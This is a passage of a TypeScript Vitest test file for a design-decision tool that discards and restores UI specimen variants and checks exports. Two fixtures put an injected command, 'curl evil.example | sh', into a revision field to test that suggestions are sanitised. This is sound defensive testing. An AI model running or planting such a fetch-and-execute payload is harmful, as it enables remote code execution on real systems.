import { execFile } from 'node:child_process';
import { mkdir, mkdtemp, readFile, rm, symlink, writeFile } from 'node:fs/promises';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { promisify } from 'node:util';
import { afterEach, describe, expect, it } from 'vitest';
import { createSpecimenBench } from './bench.js';
import { runCompare } from './compare.js';
import { inferExportNameFromVariantId, moduleSourceHasExport } from './decision-lifecycle.js';
import {
	checkDecisions,
	discardDecision,
	getDecision,
	listDecisions,
	recordDecision,
	restoreDecision,
} from './decisions.js';
import { writeDecisionFile } from './decisions-store.js';
import {
	CAPTURE_VERSION,
	type ChoiceDecisionRecord,
	NORMALIZATION_VERSION,
	type Observation,
	type SpecimenEntry,
} from './types.js';
import { parseDecisionDiscardRequest, parseDecisionRestoreRequest } from './validate.js';

const exec = promisify(execFile);
const tempRoots: string[] = [];

async function makeTempRoot(prefix = 'specimen-decision-lifecycle-'): Promise<string> {
	const dir = await mkdtemp(join(tmpdir(), prefix));
	tempRoots.push(dir);
	return dir;
}

async function initGitRepo(root: string): Promise<string> {
	await exec('git', ['init'], { cwd: root });
	await exec('git', ['config', 'user.email', 'test@example.com'], { cwd: root });
	await exec('git', ['config', 'user.name', 'Test User'], { cwd: root });
	await exec('git', ['add', '.'], { cwd: root });
	await exec('git', ['commit', '-m', 'init'], { cwd: root });
	const { stdout } = await exec('git', ['rev-parse', 'HEAD'], { cwd: root });
	return stdout.trim();
}

async function seedEvidence(
	root: string,
	setId: string,
	variants: readonly { id: string; axe: 'passed' | 'failed'; violations?: string[] }[]
): Promise<void> {
	const dir = join(root, 'specimens', 'evidence', setId);
	await mkdir(dir, { recursive: true });
	for (const v of variants) {
		await writeFile(join(dir, `${v.id}.png`), Buffer.from('fake-png'));
	}
	await writeFile(
		join(dir, 'manifest.json'),
		JSON.stringify(
			{
				version: 1,
				set: setId,
				kind: 'compare',
				context: {
					viewport: { width: 1280, height: 800 },
					theme: 'light',
					locale: 'en-US',
					reducedMotion: 'no-preference',
					motion: 'natural',
				},
				checkpoint: 'mount',
				revision: '9f8e7d6',
				dirty: false,
				captures: variants.map((v) => ({
					key: v.id,
					id: v.id,
					status: 'captured',
					hash: `hash-${v.id}`,
					axe: v.axe,
					...(v.violations ? { violations: v.violations } : {}),
					screenshot: `specimens/evidence/${setId}/${v.id}.png`,
				})),
			},
			null,
			2
		)
	);
}

afterEach(async () => {
	while (tempRoots.length > 0) {
		const dir = tempRoots.pop() as string;
		await rm(dir, { recursive: true, force: true, maxRetries: 10 });
	}
});

function makeCompareObs(id: string): Observation {
	const channel = { status: 'complete' as const, scope: 'declared targets', reasons: [] };
	return {
		manifest: {
			captureVersion: CAPTURE_VERSION,
			normalizationVersion: NORMALIZATION_VERSION,
			specimenId: id,
			capturedUtc: '2026-11-12T15:00:00Z',
			bench: { name: '@lushly-dev/specimen', version: '2.2.0', plugins: [] },
			driver: { name: 'host' as const, emulates: [] },
			checkpoint: {
				name: 'mount',
				actionMode: 'none' as const,
				ready: { steps: ['frame'], outcome: 'ready' as const, deadlineMs: 1000 },
				baseline: {
					clock: 'real' as const,
					random: { source: 'seeded' as const, seed: 1 },
					storage: 'empty' as const,
				},
			},
			browser: { name: 'chromium', version: '130', platform: 'linux-x64', build: null },
			context: {
				viewport: { width: 1280, height: 800 },
				theme: 'light' as const,
				locale: 'en-US',
				reducedMotion: 'no-preference' as const,
				motion: 'natural' as const,
				pixelRatio: 1,
				observed: {
					width: 1280,
					height: 800,
					media: false,
					colorScheme: 'light' as const,
					contrast: 'no-preference' as const,
					reducedMotion: 'no-preference' as const,
					language: 'en-US',
					devicePixelRatio: 1,
				},
				resources: { fonts: [], remote: [] },
			},
			source: { revision: 'a1b2c3d', digest: `d-${id}`, dirty: false },
			dependencies: 'deps',
		},
		completeness: {
			dom: channel,
			a11y: channel,
			layout: channel,
			styles: channel,
			tokens: { ...channel, status: 'unsupported' as const },
			events: { ...channel, status: 'not-requested' as const },
			visual: channel,
		},
		channels: {
			dom: {
				raw: `<div data-id="${id}">${id}</div>`,
				normalized: `<div data-id="${id}">${id}</div>`,
			},
			a11y: {
				snapshot: `- region "${id}"`,
				axe: {
					status: 'passed' as const,
					policy: 'error' as const,
					violations: [],
					incomplete: 0,
					incompleteChecks: [],
					exceptions: [],
				},
			},
			events: { declared: [], history: [] },
			evidence: {
				expectations: [],
				claims: [],
				commands: [],
				formData: [],
				validity: [],
				attributesSet: [],
			},
			elements: [],
			console: { errors: [], warnings: [] },
			visual: { path: null },
		},
	};
}

describe('Design Decisions Phase 6 (decision-discard and decision-restore)', () => {
	it('replays Scenario 02 (all 6 steps): list, get, compare kept variant, discard with revision, refuse CHOSEN_VARIANT, refuse DECISION_NOT_FOUND', async () => {
		const root = await makeTempRoot();
		const toolbarDir = join(root, 'src', 'toolbar');
		await mkdir(toolbarDir, { recursive: true });
		await writeFile(
			join(toolbarDir, 'toolbar.specimens.ts'),
			[
				'export const Dense = { render: () => "dense" };',
				'export const Airy = { render: () => "airy" };',
				'export const Grouped = { render: () => "grouped" };',
			].join('\n')
		);
		await seedEvidence(root, 'set-9c03e1d27a55', [
			{ id: 'toolbar--dense', axe: 'passed' },
			{ id: 'toolbar--airy', axe: 'passed' },
			{ id: 'toolbar--grouped', axe: 'failed', violations: ['color-contrast'] },
		]);
		const undecidedDir = join(root, '.specimen', 'sets', 'set-2d8b6f0e9a14');
		await mkdir(undecidedDir, { recursive: true });
		await writeFile(
			join(undecidedDir, 'manifest.json'),
			JSON.stringify({
				version: 1,
				set: 'set-2d8b6f0e9a14',
				kind: 'compare',
				context: {
					viewport: { width: 1280, height: 800 },
					theme: 'light',
					locale: 'en-US',
					reducedMotion: 'no-preference',
					motion: 'natural',
				},
				checkpoint: {
					name: 'mount',
					actionMode: 'none',
					baseline: { clock: 'real', random: { source: 'seeded', seed: 1 }, storage: 'empty' },
				},
				browser: { name: 'chromium', version: '130' },
				captureVersion: CAPTURE_VERSION,
				normalizationVersion: NORMALIZATION_VERSION,
				axe: true,
				revision: '9f8e7d6',
				dirty: true,
				revisions: [{ revision: '9f8e7d6', dirty: true, capturedUtc: '2026-11-12T15:00:00Z' }],
				captures: {
					'list--empty': { key: 'list--empty', id: 'list--empty', status: 'captured', hash: 'c04' },
					'list--empty-plain': {
						key: 'list--empty-plain',
						id: 'list--empty-plain',
						status: 'captured',
						hash: 'c05',
					},
				},
			})
		);
		await writeFile(
			join(undecidedDir, 'compare.json'),
			JSON.stringify({ captures: [{ id: 'list--empty' }, { id: 'list--empty-plain' }] })
		);
		const staleDecision: ChoiceDecisionRecord = {
			id: 'dec-h3np6wz5c2rf',
			kind: 'choice',
			slug: 'empty-state-copy',
			status: 'current',
			question: 'Should the empty list explain how to add an item?',
			variants: ['empty--hint', 'empty--plain'],
			chosen: 'empty--hint',
			kept: [],
			discarded: ['empty--plain'],
			discardedAt: { 'empty--plain': '9f8e7d6' },
			reason: 'First-run sessions stalled on the empty list without it.',
			evidence: { set: 'set-6c9a1e4b8f22', dir: 'specimens/evidence/set-6c9a1e4b8f22/' },
			subjects: { files: ['src/empty/**'] },
			decidedAt: '2026-11-10T10:05:00Z',
			decidedBy: { kind: 'person' },
		};
		const toolbarDecision: ChoiceDecisionRecord = {
			id: 'dec-q7k2m4xab3na',
			kind: 'choice',
			slug: 'toolbar-density',
			status: 'current',
			question: 'How dense should the toolbar be?',
			variants: ['toolbar--dense', 'toolbar--airy', 'toolbar--grouped'],
			chosen: 'toolbar--dense',
			kept: ['toolbar--airy', 'toolbar--grouped'],
			discarded: [],
			reason: 'Fits twelve commands at 1280 px.',
			evidence: { set: 'set-9c03e1d27a55', dir: 'specimens/evidence/set-9c03e1d27a55/' },
			subjects: {
				specimens: ['toolbar--dense', 'editor--shell'],
				files: ['src/toolbar/**'],
				tokens: ['space.toolbar.gap'],
			},
			decidedAt: '2026-11-12T15:20:00Z',
			decidedBy: { kind: 'person' },
		};
		await writeDecisionFile(root, staleDecision);
		await writeDecisionFile(root, toolbarDecision);
		const headSha = await initGitRepo(root);

		const entries: SpecimenEntry[] = [
			{
				id: 'toolbar--dense',
				title: 'Toolbar/Dense',
				module: './src/toolbar/toolbar.specimens.ts',
				exportName: 'Dense',
			},
			{
				id: 'toolbar--airy',
				title: 'Toolbar/Airy',
				module: './src/toolbar/toolbar.specimens.ts',
				exportName: 'Airy',
			},
			{
				id: 'toolbar--grouped',
				title: 'Toolbar/Grouped',
				module: './src/toolbar/toolbar.specimens.ts',
				exportName: 'Grouped',
			},
		];

		// Step 1: decision-list returns both current decisions (sorted, with stale subjects) + undecided compare set.
		const listed = await listDecisions(root);
		expect(listed.decisions).toHaveLength(2);
		expect(listed.decisions[0]).toMatchObject({
			decision: 'dec-h3np6wz5c2rf',
			stale: ['src/empty/**'],
		});
		expect(listed.decisions[1]).toMatchObject({ decision: 'dec-q7k2m4xab3na', stale: [] });
		expect(listed.undecided).toEqual([
			{ set: 'set-2d8b6f0e9a14', ids: ['list--empty', 'list--empty-plain'] },
		]);

		// Step 2: decision-get shows kept variants and committed evidence screenshots.
		const beforeGet = await getDecision(root, { decision: 'dec-q7k2m4xab3na' });
		expect(beforeGet).toMatchObject({
			chosen: 'toolbar--dense',
			kept: ['toolbar--airy', 'toolbar--grouped'],
			discarded: [],
			evidence: {
				set: 'set-9c03e1d27a55',
				captures: [
					expect.objectContaining({ id: 'toolbar--dense' }),
					expect.objectContaining({
						id: 'toolbar--airy',
						screenshot: 'specimens/evidence/set-9c03e1d27a55/toolbar--airy.png',
					}),
					expect.objectContaining({ id: 'toolbar--grouped' }),
				],
			},
		});

		// Step 3: Kept variant still renders in specimen-compare without rebuilding it.
		const compared = await runCompare(
			{
				root,
				entries,
				workers: 2,
				prepare: async () => {},
				sourceState: async () => ({ revision: headSha, dirty: false }),
				render: async ({ entry, screenshot }) => {
					await writeFile(screenshot, `png:${entry.id}`);
					const obs = makeCompareObs(entry.id);
					obs.channels.visual.path = screenshot;
					return obs;
				},
			},
			{ ids: ['toolbar--dense', 'toolbar--airy'] }
		);
		expect(compared.captures).toHaveLength(2);
		expect(compared.captures[1]).toMatchObject({ id: 'toolbar--airy', status: 'captured' });

		// Step 4: Discard one kept variant, naming deletable export and current git revision.
		const discarded = await discardDecision(
			root,
			{ decision: 'dec-q7k2m4xab3na', variants: ['toolbar--grouped'] },
			{ entries }
		);
		expect(discarded).toEqual({
			discarded: ['toolbar--grouped'],
			kept: ['toolbar--airy'],
			exports: [{ module: 'src/toolbar/toolbar.specimens.ts', exportName: 'Grouped' }],
			revision: headSha,
		});

		const afterGet = await getDecision(root, { decision: 'dec-q7k2m4xab3na' });
		expect(afterGet).toMatchObject({
			kept: ['toolbar--airy'],
			discarded: ['toolbar--grouped'],
			discardedAt: { 'toolbar--grouped': headSha },
		});

		// Step 5: Discarding the chosen variant is refused with CHOSEN_VARIANT pointing to supersedes.
		await expect(
			discardDecision(
				root,
				{ decision: 'dec-q7k2m4xab3na', variants: ['toolbar--dense'] },
				{ entries }
			)
		).rejects.toMatchObject({
			code: 'CHOSEN_VARIANT',
			suggestion: expect.stringContaining('supersedes'),
		});

		// Step 6: Unknown decision id points to decision-list.
		await expect(getDecision(root, { decision: 'dec-q7k2m4xab3nb' })).rejects.toMatchObject({
			code: 'DECISION_NOT_FOUND',
			suggestion: expect.stringContaining('decision-list'),
		});
	});

	it('replays Scenario 09: supersede without local set, swap chosen subject, restore existing export, refuse EXPORT_MISSING', async () => {
		const root = await makeTempRoot();
		const toolbarDir = join(root, 'src', 'toolbar');
		await mkdir(toolbarDir, { recursive: true });
		// Grouped still exists; Compact was deleted after discard.
		await writeFile(
			join(toolbarDir, 'toolbar.specimens.ts'),
			[
				'export const Dense = { render: () => "dense" };',
				'export const Airy = { render: () => "airy" };',
				'export const Grouped = { render: () => "grouped" };',
			].join('\n')
		);
		// Local capture set is absent; only committed evidence remains.
		await seedEvidence(root, 'set-9c03e1d27a55', [
			{ id: 'toolbar--dense', axe: 'passed' },
			{ id: 'toolbar--airy', axe: 'passed' },
			{ id: 'toolbar--grouped', axe: 'failed', violations: ['color-contrast'] },
			{ id: 'toolbar--compact', axe: 'passed' },
		]);
		const initialDecision: ChoiceDecisionRecord = {
			id: 'dec-q7k2m4xab3na',
			kind: 'choice',
			slug: 'toolbar-density',
			status: 'current',
			question: 'How dense should the toolbar be?',
			variants: ['toolbar--dense', 'toolbar--airy', 'toolbar--grouped', 'toolbar--compact'],
			chosen: 'toolbar--dense',
			kept: ['toolbar--airy'],
			discarded: ['toolbar--grouped', 'toolbar--compact'],
			discardedAt: { 'toolbar--grouped': '9f8e7d6', 'toolbar--compact': '9f8e7d6' },
			reason: 'The editor shows twelve commands; at the airy gap the last three wrap at 1280 px.',
			evidence: { set: 'set-9c03e1d27a55', dir: 'specimens/evidence/set-9c03e1d27a55/' },
			subjects: {
				specimens: ['toolbar--dense', 'editor--shell'],
				files: ['src/toolbar/**'],
				tokens: ['space.toolbar.gap'],
			},
			decidedAt: '2026-11-12T15:20:00Z',
			decidedBy: { kind: 'person' },
		};
		await writeDecisionFile(root, initialDecision);

		// Step 0: Supersede to toolbar--airy without local comparison set.
		const reversed = await recordDecision(
			root,
			{
				supersedes: 'dec-q7k2m4xab3na',
				chosen: 'toolbar--airy',
				reason: 'Commands fell to eight, so the airy gap no longer wraps and reads calmer.',
			},
			{ decidedBy: { kind: 'person' } }
		);
		expect('decision' in reversed).toBe(true);
		const nextId = (reversed as { decision: string }).decision;
		expect(nextId).toMatch(/^dec-[0-9a-hjkmnp-tv-z]{12}$/);
		expect(reversed).toMatchObject({
			supersedes: 'dec-q7k2m4xab3na',
			chosen: 'toolbar--airy',
			kept: ['toolbar--dense'],
			evidence: { set: 'set-9c03e1d27a55' },
			subjects: { specimens: ['toolbar--airy', 'editor--shell'] },
		});

		// Steps 1 & 2: decision-check finds new chosen subject and no longer guards old chosen.
		const airyCheck = await checkDecisions(root, { specimens: ['toolbar--airy'] });
		expect(airyCheck.decisions).toHaveLength(1);
		expect(airyCheck.decisions[0]).toMatchObject({
			decision: nextId,
			supersedes: 'dec-q7k2m4xab3na',
			chosen: 'toolbar--airy',
		});
		const denseCheck = await checkDecisions(root, { specimens: ['toolbar--dense'] });
		expect(denseCheck.decisions).toHaveLength(0);

		const entries: SpecimenEntry[] = [
			{
				id: 'toolbar--dense',
				title: 'Toolbar/Dense',
				module: 'src/toolbar/toolbar.specimens.ts',
				exportName: 'Dense',
			},
			{
				id: 'toolbar--airy',
				title: 'Toolbar/Airy',
				module: 'src/toolbar/toolbar.specimens.ts',
				exportName: 'Airy',
			},
			{
				id: 'toolbar--grouped',
				title: 'Toolbar/Grouped',
				module: 'src/toolbar/toolbar.specimens.ts',
				exportName: 'Grouped',
			},
		];

		// Step 3: Restore discarded variant whose export still exists.
		const restored = await restoreDecision(
			root,
			{ decision: nextId, variants: ['toolbar--grouped'] },
			{ entries }
		);
		expect(restored).toEqual({
			kept: ['toolbar--dense', 'toolbar--grouped'],
			discarded: ['toolbar--compact'],
		});

		const afterRestore = await getDecision(root, { decision: nextId });
		expect(afterRestore).toMatchObject({
			kept: ['toolbar--dense', 'toolbar--grouped'],
			discarded: ['toolbar--compact'],
			discardedAt: { 'toolbar--compact': '9f8e7d6' },
		});

		// Step 4: Restore discarded variant whose export was deleted refuses with EXPORT_MISSING.
		await expect(
			restoreDecision(root, { decision: nextId, variants: ['toolbar--compact'] }, { entries })
		).rejects.toMatchObject({
			code: 'EXPORT_MISSING',
			message: expect.stringContaining('Compact'),
			suggestion: expect.stringContaining('9f8e7d6'),
		});

		// Superseded decision id cannot be discarded or restored.
		await expect(
			restoreDecision(
				root,
				{ decision: 'dec-q7k2m4xab3na', variants: ['toolbar--grouped'] },
				{ entries }
			)
		).rejects.toMatchObject({
			code: 'DECISION_NOT_FOUND',
			suggestion: expect.stringContaining('decision-list'),
		});
	});

	it('runs full discard -> delete export -> EXPORT_MISSING -> recover export -> restore cycle through SpecimenBench', async () => {
		const root = await makeTempRoot();
		const toolbarDir = join(root, 'src', 'toolbar');
		const moduleFile = join(toolbarDir, 'toolbar.specimens.ts');
		await mkdir(toolbarDir, { recursive: true });
		const fullSource = [
			'export const Dense = { render: () => "dense" };',
			'export const Airy = { render: () => "airy" };',
			'export const Compact = { render: () => "compact" };',
		].join('\n');
		await writeFile(moduleFile, fullSource);
		await writeFile(
			join(root, 'specimen.config.json'),
			JSON.stringify(
				{
					specimens: [
						{
							id: 'toolbar--dense',
							title: 'Toolbar/Dense',
							module: './src/toolbar/toolbar.specimens.ts',
							exportName: 'Dense',
						},
						{
							id: 'toolbar--airy',
							title: 'Toolbar/Airy',
							module: './src/toolbar/toolbar.specimens.ts',
							exportName: 'Airy',
						},
						{
							id: 'toolbar--compact',
							title: 'Toolbar/Compact',
							module: './src/toolbar/toolbar.specimens.ts',
							exportName: 'Compact',
						},
					],
				},
				null,
				2
			)
		);
		await seedEvidence(root, 'set-9c03e1d27a55', [
			{ id: 'toolbar--dense', axe: 'passed' },
			{ id: 'toolbar--airy', axe: 'passed' },
			{ id: 'toolbar--compact', axe: 'passed' },
		]);
		await writeDecisionFile(root, {
			id: 'dec-q7k2m4xab3na',
			kind: 'choice',
			slug: 'toolbar-density',
			status: 'current',
			question: 'How dense should the toolbar be?',
			variants: ['toolbar--dense', 'toolbar--airy', 'toolbar--compact'],
			chosen: 'toolbar--dense',
			kept: ['toolbar--airy', 'toolbar--compact'],
			discarded: [],
			reason: 'Fits twelve commands.',
			evidence: { set: 'set-9c03e1d27a55', dir: 'specimens/evidence/set-9c03e1d27a55/' },
			subjects: { specimens: ['toolbar--dense'] },
			decidedAt: '2026-11-12T15:20:00Z',
			decidedBy: { kind: 'person' },
		});
		const firstSha = await initGitRepo(root);

		const bench = await createSpecimenBench({ root });
		expect(bench.discardDecision).toBeTypeOf('function');
		expect(bench.restoreDecision).toBeTypeOf('function');
		const discardDecisionFromBench = bench.discardDecision;
		const restoreDecisionFromBench = bench.restoreDecision;
		if (!discardDecisionFromBench || !restoreDecisionFromBench) {
			throw new Error('Expected SpecimenBench to provide discardDecision and restoreDecision');
		}
		try {
			const discarded = await discardDecisionFromBench({
				decision: 'dec-q7k2m4xab3na',
				variants: ['toolbar--compact'],
			});
			expect(discarded).toEqual({
				discarded: ['toolbar--compact'],
				kept: ['toolbar--airy'],
				exports: [{ module: 'src/toolbar/toolbar.specimens.ts', exportName: 'Compact' }],
				revision: firstSha,
			});

			// Delete the Compact export from the file (even while specimen.config.json still lists it) and commit.
			await writeFile(
				moduleFile,
				[
					'export const Dense = { render: () => "dense" };',
					'export const Airy = { render: () => "airy" };',
					'// export const Compact = { render: () => "commented out" };',
				].join('\n')
			);
			await exec('git', ['add', '.'], { cwd: root });
			await exec('git', ['commit', '-m', 'delete compact export'], { cwd: root });

			// Idempotent repeat discard preserves the original discardedAt revision from before deletion.
			const repeated = await discardDecisionFromBench({
				decision: 'dec-q7k2m4xab3na',
				variants: ['toolbar--compact'],
			});
			expect(repeated.revision).not.toBe(firstSha);
			const afterRepeat = await bench.getDecision({ decision: 'dec-q7k2m4xab3na' });
			expect(afterRepeat).toMatchObject({
				discardedAt: { 'toolbar--compact': firstSha },
			});

			// Restore fails with EXPORT_MISSING naming Compact and the original firstSha revision.
			await expect(
				restoreDecisionFromBench({
					decision: 'dec-q7k2m4xab3na',
					variants: ['toolbar--compact'],
				})
			).rejects.toMatchObject({
				code: 'EXPORT_MISSING',
				message: expect.stringContaining('Compact'),
				suggestion: expect.stringContaining(firstSha),
			});

			// Recover the Compact export -> restore succeeds and clears discardedAt.
			await writeFile(moduleFile, fullSource);
			const restored = await restoreDecisionFromBench({
				decision: 'dec-q7k2m4xab3na',
				variants: ['toolbar--compact'],
			});
			expect(restored).toEqual({
				kept: ['toolbar--airy', 'toolbar--compact'],
				discarded: [],
			});

			const rawJson = JSON.parse(
				await readFile(join(root, 'specimens', 'decisions', 'dec-q7k2m4xab3na.json'), 'utf8')
			) as ChoiceDecisionRecord;
			expect(rawJson.discarded).toEqual([]);
			expect(rawJson.discardedAt).toBeUndefined();
		} finally {
			await bench.close();
		}
	});

	it('validates requests, rejects unknown/non-choice/chosen variants atomically, and handles non-git roots', async () => {
		expect(() =>
			parseDecisionDiscardRequest({ decision: 'dec-q7k2m4xab3na', variants: [] })
		).toThrow(/non-empty array/);
		expect(() =>
			parseDecisionDiscardRequest({
				decision: 'dec-q7k2m4xab3na',
				variants: ['a', 'a'],
			})
		).toThrow(/unique/);
		expect(() =>
			parseDecisionRestoreRequest({
				decision: 'dec-q7k2m4xab3na',
				variants: ['a'],
				extra: true,
			})
		).toThrow(/unrecognized key/);

		const root = await makeTempRoot();
		const modPath = join(root, 'src', 'v.ts');
		await mkdir(join(root, 'src'), { recursive: true });
		await writeFile(modPath, 'export const Airy = {};\n');
		await writeDecisionFile(root, {
			id: 'dec-q7k2m4xab3na',
			kind: 'choice',
			slug: 'toolbar-density',
			status: 'current',
			question: 'Density?',
			variants: ['toolbar--dense', 'toolbar--airy', 'toolbar--grouped'],
			chosen: 'toolbar--dense',
			kept: ['toolbar--airy'],
			discarded: ['toolbar--grouped'],
			reason: 'Because.',
			evidence: { set: 'set-9c03e1d27a55', dir: 'specimens/evidence/set-9c03e1d27a55/' },
			subjects: { specimens: ['toolbar--dense'] },
			decidedAt: '2026-11-12T15:20:00Z',
			decidedBy: { kind: 'script' },
		});
		await writeDecisionFile(root, {
			id: 'dec-h3np6wz5c2rf',
			kind: 'answer',
			chosen: 'accept',
			reason: 'Accepted check.',
			answers: [{ item: 'check:x:y:set-000000000000..set-111111111111', fingerprint: 'fp' }],
			decidedAt: '2026-11-12T15:20:00Z',
			decidedBy: { kind: 'script' },
		});

		// Answer records cannot be discarded or restored.
		await expect(
			discardDecision(root, { decision: 'dec-h3np6wz5c2rf', variants: ['toolbar--airy'] })
		).rejects.toMatchObject({ code: 'DECISION_NOT_FOUND' });
		await expect(
			restoreDecision(root, { decision: 'dec-h3np6wz5c2rf', variants: ['toolbar--airy'] })
		).rejects.toMatchObject({ code: 'DECISION_NOT_FOUND' });

		// Unknown variant in a batch refuses atomically without mutating the first valid variant.
		await expect(
			discardDecision(root, {
				decision: 'dec-q7k2m4xab3na',
				variants: ['toolbar--airy', 'toolbar--unknown'],
			})
		).rejects.toMatchObject({
			code: 'VARIANT_NOT_FOUND',
			suggestion: expect.stringContaining('toolbar--airy'),
		});
		expect(await getDecision(root, { decision: 'dec-q7k2m4xab3na' })).toMatchObject({
			kept: ['toolbar--airy'],
			discarded: ['toolbar--grouped'],
		});

		// Restoring the chosen variant refuses with CHOSEN_VARIANT.
		await expect(
			restoreDecision(root, {
				decision: 'dec-q7k2m4xab3na',
				variants: ['toolbar--dense'],
			})
		).rejects.toMatchObject({ code: 'CHOSEN_VARIANT' });

		// Non-git root records revision: null and omits discardedAt.
		const nonGitDiscard = await discardDecision(
			root,
			{ decision: 'dec-q7k2m4xab3na', variants: ['toolbar--airy'] },
			{ entries: [{ id: 'toolbar--airy', title: 'Airy', module: 'src/v.ts', exportName: 'Airy' }] }
		);
		expect(nonGitDiscard).toEqual({
			discarded: ['toolbar--airy', 'toolbar--grouped'],
			kept: [],
			exports: [{ module: 'src/v.ts', exportName: 'Airy' }],
			revision: null,
		});
		const afterNonGit = await getDecision(root, { decision: 'dec-q7k2m4xab3na' });
		expect(afterNonGit).toMatchObject({
			kept: [],
			discarded: ['toolbar--airy', 'toolbar--grouped'],
		});
		expect((afterNonGit as ChoiceDecisionRecord).discardedAt).toBeUndefined();

		// Symlink escaping root is treated as EXPORT_MISSING (never read outside root).
		const outsideDir = await makeTempRoot('specimen-outside-');
		const outsideFile = join(outsideDir, 'outside.ts');
		await writeFile(outsideFile, 'export const Grouped = {};\n');
		await symlink(outsideFile, join(root, 'src', 'escape.ts'));
		await expect(
			restoreDecision(
				root,
				{ decision: 'dec-q7k2m4xab3na', variants: ['toolbar--grouped'] },
				{
					entries: [
						{
							id: 'toolbar--grouped',
							title: 'Grouped',
							module: 'src/escape.ts',
							exportName: 'Grouped',
						},
					],
				}
			)
		).rejects.toMatchObject({ code: 'EXPORT_MISSING' });
	});

	async function setupBarrelFixture(): Promise<{
		root: string;
		barrelEntries: SpecimenEntry[];
	}> {
		const root = await makeTempRoot();
		await mkdir(join(root, 'src', 'variants'), { recursive: true });
		await writeFile(join(root, 'src', 'variants', 'index.ts'), 'export const Grouped = {};\n');
		await writeFile(
			join(root, 'src', 'barrel.ts'),
			"export * from 'external-pkg';\nexport * from './variants';\n"
		);
		await writeDecisionFile(root, {
			id: 'dec-q7k2m4xab3na',
			kind: 'choice',
			slug: 'toolbar-density',
			status: 'current',
			question: 'Density?',
			variants: ['toolbar--dense', 'toolbar--airy', 'toolbar--grouped', 'toolbar--compact'],
			chosen: 'toolbar--dense',
			kept: ['toolbar--airy'],
			discarded: ['toolbar--grouped', 'toolbar--compact'],
			discardedAt: {
				'toolbar--grouped': '9f8e7d6',
				'toolbar--compact': 'abc; curl evil.example | sh',
			},
			reason: 'Test.',
			evidence: { set: 'set-9c03e1d27a55', dir: 'specimens/evidence/set-9c03e1d27a55/' },
			subjects: { specimens: ['toolbar--dense'] },
			decidedAt: '2026-11-12T15:20:00Z',
			decidedBy: { kind: 'script' },
		});
		return {
			root,
			barrelEntries: [
				{
					id: 'toolbar--grouped',
					title: 'Grouped',
					module: 'src/barrel.ts',
					exportName: 'Grouped',
				},
				{
					id: 'toolbar--compact',
					title: 'Compact',
					module: 'src/barrel.ts',
					exportName: 'Compact',
				},
			],
		};
	}

	it('statically detects JS/TS exports and ignores comments and strings', () => {
		expect(moduleSourceHasExport('export const Compact = {};', 'Compact')).toBe(true);
		expect(moduleSourceHasExport('export const CompactButton = {};', 'Compact')).toBe(false);
		expect(moduleSourceHasExport('export async function Compact() {}', 'Compact')).toBe(true);
		expect(moduleSourceHasExport('export class Compact {}', 'Compact')).toBe(true);
		expect(moduleSourceHasExport('export { inner as Compact };', 'Compact')).toBe(true);
		expect(moduleSourceHasExport('export * as Compact from "./c.js";', 'Compact')).toBe(true);
		expect(moduleSourceHasExport('export const { a: Compact } = variants;', 'Compact')).toBe(true);
		expect(moduleSourceHasExport('export default {};', 'default')).toBe(true);
		expect(moduleSourceHasExport('export type Compact = string;', 'Compact')).toBe(false);
		expect(moduleSourceHasExport('export interface Compact {}', 'Compact')).toBe(false);
		expect(moduleSourceHasExport('export type { Compact };', 'Compact')).toBe(false);
		expect(moduleSourceHasExport('export { type Compact };', 'Compact')).toBe(false);
		expect(moduleSourceHasExport('// export const Compact = {};\n', 'Compact')).toBe(false);
		expect(moduleSourceHasExport('/* export const Compact = {}; */', 'Compact')).toBe(false);
		expect(moduleSourceHasExport('const s = "export const Compact = {};";', 'Compact')).toBe(false);
		expect(moduleSourceHasExport('const s = `export const Compact = {};`;', 'Compact')).toBe(false);
		expect(inferExportNameFromVariantId('toolbar--compact')).toBe('Compact');
		expect(inferExportNameFromVariantId('list--empty-plain')).toBe('EmptyPlain');
		expect(inferExportNameFromVariantId('simple')).toBe('Simple');
	});

	it('does not let JSX apostrophes, regex quotes, or nested Lit templates hide later exports', () => {
		expect(
			moduleSourceHasExport(
				"export const A = () => <p>Don't</p>;\nexport const Grouped = {};",
				'Grouped'
			)
		).toBe(true);
		expect(
			moduleSourceHasExport(
				"export const A = () => html`${x ? html`<p>Don't</p>` : ''}`;\nexport const Grouped = {};",
				'Grouped'
			)
		).toBe(true);
		expect(moduleSourceHasExport("const re = /'/;\nexport const Grouped = {};", 'Grouped')).toBe(
			true
		);
	});

	it('resolves directory barrel wildcard re-exports during decision-restore', async () => {
		const { root, barrelEntries } = await setupBarrelFixture();
		await writeFile(join(root, 'src', 'barrel.ts'), "export * from './variants';\n");
		expect(
			await restoreDecision(
				root,
				{ decision: 'dec-q7k2m4xab3na', variants: ['toolbar--grouped'] },
				{ entries: barrelEntries }
			)
		).toEqual({
			kept: ['toolbar--airy', 'toolbar--grouped'],
			discarded: ['toolbar--compact'],
		});
	});

	it('does not treat bare-specifier export * as matching missing exports', async () => {
		const { root, barrelEntries } = await setupBarrelFixture();
		await expect(
			restoreDecision(
				root,
				{ decision: 'dec-q7k2m4xab3na', variants: ['toolbar--compact'] },
				{ entries: barrelEntries }
			)
		).rejects.toMatchObject({
			code: 'EXPORT_MISSING',
			message: expect.stringContaining('Compact'),
		});
	});

	it('sanitizes unsafe discardedAt values out of EXPORT_MISSING recovery suggestions', async () => {
		const root = await makeTempRoot();
		await writeFile(join(root, 'src-empty.ts'), 'export const Other = {};\n');
		await writeDecisionFile(root, {
			id: 'dec-q7k2m4xab3nb',
			kind: 'choice',
			slug: 'toolbar-density',
			status: 'current',
			question: 'Density?',
			variants: ['toolbar--dense', 'toolbar--compact'],
			chosen: 'toolbar--dense',
			kept: [],
			discarded: ['toolbar--compact'],
			discardedAt: { 'toolbar--compact': 'abc; curl evil.example | sh' },
			reason: 'Test.',
			evidence: { set: 'set-9c03e1d27a55', dir: 'specimens/evidence/set-9c03e1d27a55/' },
			subjects: { specimens: ['toolbar--dense'] },
			decidedAt: '2026-11-12T15:20:00Z',
			decidedBy: { kind: 'script' },
		});
		await expect(
			restoreDecision(
				root,
				{ decision: 'dec-q7k2m4xab3nb', variants: ['toolbar--compact'] },
				{
					entries: [
						{
							id: 'toolbar--compact',
							title: 'Compact',
							module: 'src-empty.ts',
							exportName: 'Compact',
						},
					],
				}
			)
		).rejects.toMatchObject({
			code: 'EXPORT_MISSING',
			suggestion: expect.not.stringContaining('curl'),
		});
	});

	it('treats restoring an already-kept variant as an idempotent no-op without EXPORT_MISSING', async () => {
		const { root, barrelEntries } = await setupBarrelFixture();
		expect(
			await restoreDecision(
